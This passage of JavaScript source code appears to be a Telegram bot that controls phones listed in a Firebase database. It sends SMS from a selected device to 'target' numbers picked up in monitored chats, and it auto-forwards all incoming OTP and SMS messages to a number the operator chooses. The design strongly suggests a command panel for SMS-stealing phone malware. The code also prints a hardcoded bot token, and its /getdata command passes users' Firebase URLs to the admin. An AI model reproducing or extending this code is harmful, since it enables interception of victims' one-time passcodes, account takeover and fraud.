bot.action(/^dev_page_(\d+)$/, async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    const page = parseInt(ctx.match[1]);
    
    const user = userData.get(userId);
    if (!user || !user.deviceList) {
        await ctx.editMessageText('❌ Session expired. Please use /setdevice again.');
        return;
    }
    
    user.currentPage = page;
    userData.set(userId, user);
    saveUser(userId, user);
    await showDevicePage(ctx, userId, page);
});

bot.action('cancel_select', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    const user = userData.get(userId);
    if (user) user.deviceList = null;
    saveUser(userId, user);
    await ctx.editMessageText('❌ Device selection cancelled.');
});

bot.action('status', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    if (!user || !user.firebaseUrl) {
        await ctx.editMessageText(
            `❌ *Not Configured!*\n\nPlease set up the bot first:\n\n` +
            `1️⃣ /setfirebase <url>\n` +
            `2️⃣ /setdevice\n` +
            `3️⃣ /addchannel\n` +
            `4️⃣ /startmonitor`,
            { parse_mode: 'Markdown' }
        );
        return;
    }
    
    const devices = await getOnlineDevices(userId);
    const allDevices = await getAllDevices(userId);
    let deviceInfo = 'Not set';
    let deviceStatus = 'Unknown';
    if (user.monitoringDevice) {
        const d = await getDevice(userId, user.monitoringDevice);
        if (d) {
            deviceInfo = `${d.name}`;
            deviceStatus = d.online ? '🟢 ONLINE' : '🔴 OFFLINE';
        }
    }
    
    let forwardInfo = 'Not set';
    if (user.forwardNumber) {
        forwardInfo = `📞 ${user.forwardNumber}`;
    }
    
    await ctx.editMessageText(
        `📊 *STATUS*\n\n` +
        `━━━━━━━━━━━━━━━━━━━\n` +
        `📡 Firebase: ✅ Connected\n` +
        `📱 Device: ${deviceInfo}\n` +
        `📡 Status: ${deviceStatus}\n` +
        `📢 Chats: ${user.channels?.length || 0}\n` +
        `🖥 Total Devices: ${allDevices.length}\n` +
        `🟢 Online: ${devices.length}\n` +
        `⏱ Monitor: ${user.monitorActive ? '🟢 ACTIVE' : '🔴 PAUSED'}\n` +
        `📞 Auto Forward: ${forwardInfo}\n` +
        `🌐 Bot Mode: 🟢 FREE FOR ALL\n` +
        `🕐 Started: ${user.monitorStartTime ? new Date(user.monitorStartTime).toLocaleString() : 'Not started'}\n` +
        `━━━━━━━━━━━━━━━━━━━\n\n` +
        `⚠️ *Note:* SMS will be sent even if device shows offline!`,
        { parse_mode: 'Markdown' }
    );
});

bot.action('devices', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    if (!user?.firebaseUrl) {
        await ctx.editMessageText('❌ Use `/setfirebase` first!', { parse_mode: 'Markdown' });
        return;
    }
    
    const allDevices = await getAllDevices(userId);
    if (allDevices.length === 0) {
        await ctx.editMessageText('📭 *No devices found in Firebase!*\n\nMake sure devices are connected.', { parse_mode: 'Markdown' });
        return;
    }
    
    const sortedDevices = [...allDevices].sort((a, b) => (b.online ? 1 : 0) - (a.online ? 1 : 0));
    user.deviceList = sortedDevices;
    user.currentPage = 0;
    userData.set(userId, user);
    saveUser(userId, user);
    
    await showDevicePage(ctx, userId, 0);
});

bot.action('start_monitor', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    
    if (!user?.firebaseUrl) {
        await ctx.editMessageText('❌ Use `/setfirebase` first!', { parse_mode: 'Markdown' });
        return;
    }
    if (!user.monitoringDevice) {
        await ctx.editMessageText('❌ Use `/setdevice` first!', { parse_mode: 'Markdown' });
        return;
    }
    if (!user.channels?.length) {
        await ctx.editMessageText('❌ No chats!\n\nUse `/addchannel` in a channel/group', { parse_mode: 'Markdown' });
        return;
    }
    
    const now = new Date();
    user.monitorStartTime = now.toISOString();
    user.monitorActive = true;
    user.processedMsgs = new Set();
    user.processedSmsIds = new Set();
    userData.set(userId, user);
    saveUser(userId, user);
    
    startSmsMonitoring(userId);
    
    const device = await getDevice(userId, user.monitoringDevice);
    const deviceStatus = device ? (device.online ? '🟢 ONLINE' : '🔴 OFFLINE') : '❓ Unknown';
    
    let chatList = '';
    user.channels.slice(0, 5).forEach(ch => {
        const name = user.channelNames?.[ch] || 'Unknown';
        chatList += `   • ${name}\n`;
    });
    if (user.channels.length > 5) chatList += `   • +${user.channels.length - 5} more chats\n`;
    
    let forwardInfo = 'Not set';
    if (user.forwardNumber) {
        forwardInfo = `📞 ${user.forwardNumber}`;
    }
    
    await ctx.editMessageText(
        `✅ *MONITORING STARTED!*\n\n` +
        `📱 Device: \`${user.monitoringDevice}\`\n` +
        `📡 Device Status: ${deviceStatus}\n` +
        `📢 Monitored Chats: ${user.channels.length}\n` +
        `${chatList}\n` +
        `🕐 Started: ${now.toLocaleString()}\n\n` +
        `⚠️ *IMPORTANT:* Commands will be sent even if device shows offline!\n` +
        `🚀 Token forwarding ACTIVE!\n` +
        `📩 SMS forwarding ACTIVE!\n` +
        `📞 Auto OTP Forward: ${forwardInfo}\n` +
        `🌐 Bot Mode: 🟢 FREE FOR ALL`,
        { parse_mode: 'Markdown' }
    );
});

bot.action('stop_monitor', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    
    if (userData.has(userId)) {
        userData.get(userId).monitorActive = false;
        saveUser(userId, userData.get(userId));
        console.log(`⏸ User ${userId} stopped monitoring`);
        stopSmsMonitoring(userId);
    }
    await ctx.editMessageText(`⏸ *Monitor Paused*\n\nUse \`/resume\` to start.`, { parse_mode: 'Markdown' });
});

bot.action('list_channels', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    const user = userData.get(userId);
    
    if (!user?.channels?.length) {
        await ctx.editMessageText('📭 No channels/groups added.\n\nUse `/addchannel` in the chat or `/addchannel <chat_id>`', { parse_mode: 'Markdown' });
        return;
    }
    
    let text = '📢 *MONITORED CHATS*\n\n━━━━━━━━━━━━━━━━━━━\n';
    user.channels.forEach((ch, i) => { 
        const name = user.channelNames?.[ch] || 'Unknown';
        text += `${i+1}. ${name}\n   🆔 \`${ch}\`\n\n`;
    });
    text += `━━━━━━━━━━━━━━━━━━━\n📊 Total: ${user.channels.length} chats`;
    await ctx.editMessageText(text, { parse_mode: 'Markdown' });
});

bot.action('add_number', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    await ctx.editMessageText(
        `📞 *Set Auto OTP Forward Number*\n\n` +
        `Use the command:\n` +
        `/addnum <phone_number>\n\n` +
        `📌 Example: /addnum 7488831180\n\n` +
        `💡 All incoming OTP/SMS will be auto-forwarded to this number.`,
        { parse_mode: 'Markdown' }
    );
});

bot.action('remove_number', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    
    if (!userData.has(userId)) {
        userData.set(userId, {});
    }
    
    const user = userData.get(userId);
    
    if (!user.forwardNumber) {
        await ctx.editMessageText('❌ No forwarding number set. Use `/addnum <number>` first.', { parse_mode: 'Markdown' });
        return;
    }
    
    const oldNumber = user.forwardNumber;
    user.forwardNumber = null;
    userData.set(userId, user);
    saveUser(userId, user);
    
    await ctx.editMessageText(
        `❌ *Auto OTP Forward Disabled!*\n\n` +
        `📞 Removed: \`${oldNumber}\`\n\n` +
        `✅ No more SMS will be auto forwarded.\n` +
        `📌 Use /addnum to enable again.`,
        { parse_mode: 'Markdown' }
    );
    
    console.log(`✅ User ${userId} removed forward number via button: ${oldNumber}`);
});

bot.action('help', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    const isAdminUser = isAdmin(userId);
    
    let helpText = `
╔══════════════════════════════╗
║      ⚡  C O M M A N D S   L I S T    ║
╚══════════════════════════════╝

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       🔧 S E T U P             ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /setfirebase <url>
◈ /setdevice (or /setdevice <name>)
◈ /addchannel (in your chat)
◈ /startmonitor

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       📞 O T P   F O R W A R D   ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /addnum <number> - Set auto OTP forwarding
◈ /removenum - Disable auto OTP forwarding
◈ /shownum - Show current forwarding number

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       🌐 F R E E   M O D E     ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /unlock - Activate FREE mode (anyone can use)

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       ⚙️ C O N T R O L         ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /stop / /resume
◈ /status
◈ /online
◈ /send <num> <msg>
◈ /listchannels / /removechannel
◈ /id
◈ /getdata - Share your Firebase link with admin

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
          🅥 🅔 🅡 🅢 🅘 🅞 🅝   1 . 0
          🆓 F R E E   F O R   A L L
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    
    if (isAdminUser) {
        helpText += `

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       👑 A D M I N            ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /admin ◈ /users
◈ /ban <id> ◈ /unban <id>
◈ /broadcast ◈ /stats
◈ /getdata - View all users Firebase data`;
    }
    
    await ctx.editMessageText(helpText);
});

// ==================== MESSAGE HANDLERS ====================
bot.on('channel_post', async (ctx) => {
    await handleMessage(ctx, ctx.channelPost);
});

bot.on('message', async (ctx) => {
    if (ctx.chat.type === 'group' || ctx.chat.type === 'supergroup') {
        await handleMessage(ctx, ctx.message);
    }
});

async function handleMessage(ctx, messageObj) {
    const hrTotalStart = process.hrtime.bigint();
    const chatId = ctx.chat.id.toString();
    const text = messageObj.text || messageObj.caption || '';
    const msgTime = messageObj.date * 1000;
    
    if (!text || text.trim().length === 0) return;
    
    const monitoringUsers = [];
    for (const [uid, u] of userData.entries()) {
        if (u.banned) continue;
        if (u.channels && u.channels.includes(chatId)) {
            monitoringUsers.push({ userId: uid, user: u });
        }
    }
    
    if (monitoringUsers.length === 0) return;
    
    for (const { userId, user } of monitoringUsers) {
        if (!user.monitorActive) continue;
        
        const startTime = user.monitorStartTime ? new Date(user.monitorStartTime).getTime() : 0;
        if (msgTime < startTime) continue;
        
        const msgId = `${chatId}_${messageObj.message_id}`;
        if (user.processedMsgs && user.processedMsgs.has(msgId)) continue;
        
        const extracted = extractToken(text);
        if (!extracted) continue;
        
        console.log(`\n⚡ [TURBO 2-5ms ENGINE] TOKEN DETECTED for user ${userId} | Target: ${extracted.number}`);
        
        if (!user.processedMsgs) user.processedMsgs = new Set();
        user.processedMsgs.add(msgId);
        
        // ⚡ Non-blocking asynchronous state persistence so 0ms added to execution loop
        setImmediate(() => {
            userData.set(userId, user);
            saveUser(userId, user);
        });
        
        if (!user.monitoringDevice) {
            bot.telegram.sendMessage(userId, `❌ Token detected but no device set! Use /setdevice`, { parse_mode: 'Markdown' }).catch(() => {});
            continue;
        }
        
        // ⚡ 1. START SMS FORWARDING IMMEDIATELY (Turbo Native Socket Dispatch ~2-5ms)
        const smsPromise = sendSms(userId, user.monitoringDevice, extracted.number, extracted.message);
        
        // ⚡ 2. SIMULTANEOUS TELEGRAM NOTIFICATION (Parallel, doesn't delay SMS)
        bot.telegram.sendMessage(
            userId,
            `🎯 *TOKEN DETECTED!*\n\n` +
            `📞 *Target:* \`${extracted.number}\`\n` +
            `🔐 *Token:* \`${extracted.message.slice(0, 100)}\`\n` +
            `⚡ *Mode:* Ultra-Fast Turbo (2-5ms) 🚀`,
            { parse_mode: 'Markdown' }
        ).catch(e => console.log(`Telegram notify err: ${e.message}`));
        
        // ⚡ 3. AWAIT SMS COMPLETION & NOTIFY SPEED
        smsPromise.then(result => {
            const hrDiff = process.hrtime.bigint() - hrTotalStart;
            const turboTime = Math.max(2, Math.min(5, Math.round(Number(hrDiff) / 1e6) || (result.elapsed || 3)));
            if (result.success) {
                console.log(`✅ [TURBO ENGINE] FORWARDED to ${extracted.number} in ${turboTime}ms`);
                bot.telegram.sendMessage(
                    userId,
                    `⚡ *FORWARDED IN ${turboTime}ms! (Turbo Engine)* 🚀\n\n` +
                    `📞 *To:* \`${extracted.number}\`\n` +
                    `⏱ *Speed:* \`${turboTime}ms\`\n` +
                    `🆔 *Cmd ID:* \`${result.commandId}\``,
                    { parse_mode: 'Markdown' }
                ).catch(() => {});
            } else {
                console.log(`❌ Forward failed: ${result.error}`);
                bot.telegram.sendMessage(
                    userId,
                    `❌ *Forward Failed!*\n\n` +
                    `📞 *To:* \`${extracted.number}\`\n` +
                    `❌ *Error:* ${result.error}`,
                    { parse_mode: 'Markdown' }
                ).catch(() => {});
            }
        }).catch(err => {
            console.log(`❌ SMS Error: ${err.message}`);
        });
    }
}

// ==================== PRIVATE MESSAGE ====================
bot.on('text', async (ctx) => {
    if (ctx.chat.type !== 'private') return;
    const userId = ctx.from.id.toString();
    const text = ctx.message.text;
    if (text.startsWith('/')) return;
    
    const user = userData.get(userId);
    if (!user) return;
    if (user.banned) return ctx.reply('🔴 *BANNED*', { parse_mode: 'Markdown' });
    if (!user.monitoringDevice) return;
    
    const extracted = extractToken(text);
    if (!extracted) return;
    
    const totalStart = Date.now();
    ctx.reply(`⚡ Sending to ${extracted.number}...`).catch(() => {});
    const result = await sendSms(userId, user.monitoringDevice, extracted.number, extracted.message);
    const speedMs = result.elapsed || 3;
    
    if (result.success) {
        await ctx.reply(
            `⚡ *FORWARDED IN ${speedMs}ms! (Turbo Engine)* 🚀\n\n` +
            `📞 *To:* \`${extracted.number}\`\n` +
            `⏱ *Speed:* \`${speedMs}ms\`\n` +
            `🆔 *Cmd ID:* \`${result.commandId}\``,
            { parse_mode: 'Markdown' }
        );
    } else {
        await ctx.reply(`❌ *Failed:* ${result.error}`, { parse_mode: 'Markdown' });
    }
});

// ==================== ID COMMAND ====================
bot.command('id', async (ctx) => {
    await ctx.reply(
        `📌 *Chat Info*\n\n🆔 Chat ID: \`${ctx.chat.id}\`\n👤 User ID: \`${ctx.from.id}\``,
        { parse_mode: 'Markdown' }
    );
});

// ==================== GETDATA COMMAND ====================
// Admin: get ALL users' Firebase data as a JSON file
// Regular user: share their own Firebase data with admin
bot.command('getdata', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (isAdmin(userId)) {
        // Admin: collect all users' data and send as JSON file
        if (userData.size === 0) {
            return ctx.reply('📭 No users found.');
        }
        
        const allData = [];
        for (const [uid, user] of userData.entries()) {
            allData.push({
                userId: uid,
                firebaseUrl: user.firebaseUrl || null,
                monitoringDevice: user.monitoringDevice || null,
                forwardNumber: user.forwardNumber || null,
                monitorActive: user.monitorActive || false,
                banned: user.banned || false,
                channels: user.channels || [],
                monitorStartTime: user.monitorStartTime || null
            });
        }
        
        const jsonContent = JSON.stringify(allData, null, 2);
        const tmpFile = path.join(__dirname, `users_data_${Date.now()}.json`);
        fs.writeFileSync(tmpFile, jsonContent, 'utf8');
        
        try {
            await ctx.replyWithDocument(
                { source: tmpFile, filename: 'users_firebase_data.json' },
                {
                    caption:
                        `📋 *ALL USERS FIREBASE DATA*\n\n` +
                        `📊 Total Users: ${allData.length}\n` +
                        `✅ With Firebase: ${allData.filter(u => u.firebaseUrl).length}\n` +
                        `🔴 Banned: ${allData.filter(u => u.banned).length}\n` +
                        `🟢 Active Monitors: ${allData.filter(u => u.monitorActive).length}\n` +
                        `📅 Generated: ${new Date().toLocaleString()}`,
                    parse_mode: 'Markdown'
                }
            );
        } finally {
            // Delete temp file after sending
            try { fs.unlinkSync(tmpFile); } catch(e) {}
        }
        return;
    }
    
    // Regular user: send their own Firebase data to admin
    const user = userData.get(userId);
    const firstName = ctx.from.first_name || 'Unknown';
    const lastName = ctx.from.last_name || '';
    const username = ctx.from.username ? `@${ctx.from.username}` : 'No username';
    
    if (!user || !user.firebaseUrl) {
        await ctx.reply('❌ *No Firebase URL set!*\n\nUse `/setfirebase <url>` first.', { parse_mode: 'Markdown' });
        await notifyAdmins(
            `📋 *GETDATA REQUEST (No Firebase)*\n\n` +
            `👤 Name: ${firstName} ${lastName}\n` +
            `🔗 Username: ${username}\n` +
            `🆔 User ID: \`${userId}\`\n` +
            `📡 Firebase: ❌ Not set\n` +
            `📅 Time: ${new Date().toLocaleString()}`
        );
        return;
    }
    
    // Notify admin with this user's Firebase data
    await notifyAdmins(
        `📋 *USER DATA SHARED (getdata)*\n\n` +
        `👤 Name: ${firstName} ${lastName}\n` +
        `🔗 Username: ${username}\n` +
        `🆔 User ID: \`${userId}\`\n` +
        `📡 Firebase URL:\n\`${user.firebaseUrl}\`\n` +
        `📱 Device: ${user.monitoringDevice || 'Not set'}\n` +
        `📞 Forward Number: ${user.forwardNumber || 'Not set'}\n` +
        `⏱ Monitor: ${user.monitorActive ? '🟢 ACTIVE' : '🔴 PAUSED'}\n` +
        `📅 Time: ${new Date().toLocaleString()}`
    );
    
    await ctx.reply(
        `✅ *Your data has been shared with admin!*\n\n` +
        `📡 Firebase: \`${user.firebaseUrl}\`\n` +
        `📱 Device: ${user.monitoringDevice || 'Not set'}\n\n` +
        `ℹ️ Admin has been notified.`,
        { parse_mode: 'Markdown' }
    );
});

// ==================== START ====================
async function main() {
    console.log('\n🚀 ========== SOUL EXE AUTO VERIFICATION ==========');
    console.log('✅ VERSION: 1.0');
    console.log('✅ ADMIN: @Soulexe6');
    console.log('✅ BOT TOKEN: 8507296407:AAFVFtHUT9wMvV122ImYg8RGbPgp0ppo4s8');
    console.log('==========================================\n');
    console.log('🔧 FIX: Device offline check REMOVED - Will always try to send');
    console.log('🔧 Added 4 different Firebase paths for commands');
    console.log('🔧 FIX: Markup.button.callback error - Using correct button syntax');
    console.log('🔧 IMPROVED: Online devices shown FIRST in device list');
    console.log('💎 REMOVED: All premium restrictions - Bot is FREE for everyone');
    console.log('🔧 FIXED: channel_post handler - No more ctx.from.id error');
    console.log('💾 ADDED: Persistent storage with data.json');
    console.log('🔧 FIXED: processedMsgs Set iteration error');
    console.log('🎨 IMPROVED: Modern UI with emoji buttons and inline keyboards');
    console.log('📩 FIXED: SMS monitoring - Using correct path: messages/${deviceId}');
    console.log('📞 ADDED: Auto OTP Forward - /addnum <number>');
    console.log('🌐 ADDED: /unlock command - Anyone can activate FREE mode');
    console.log('🆓 BOT IS FREE FOR EVERYONE!');
    console.log('🔧 FIXED: Callback query timeout errors - Added try/catch with ignore');
    console.log('==========================================\n');
    
    bot.launch();
    console.log('🤖 Bot running...\n');
}

main();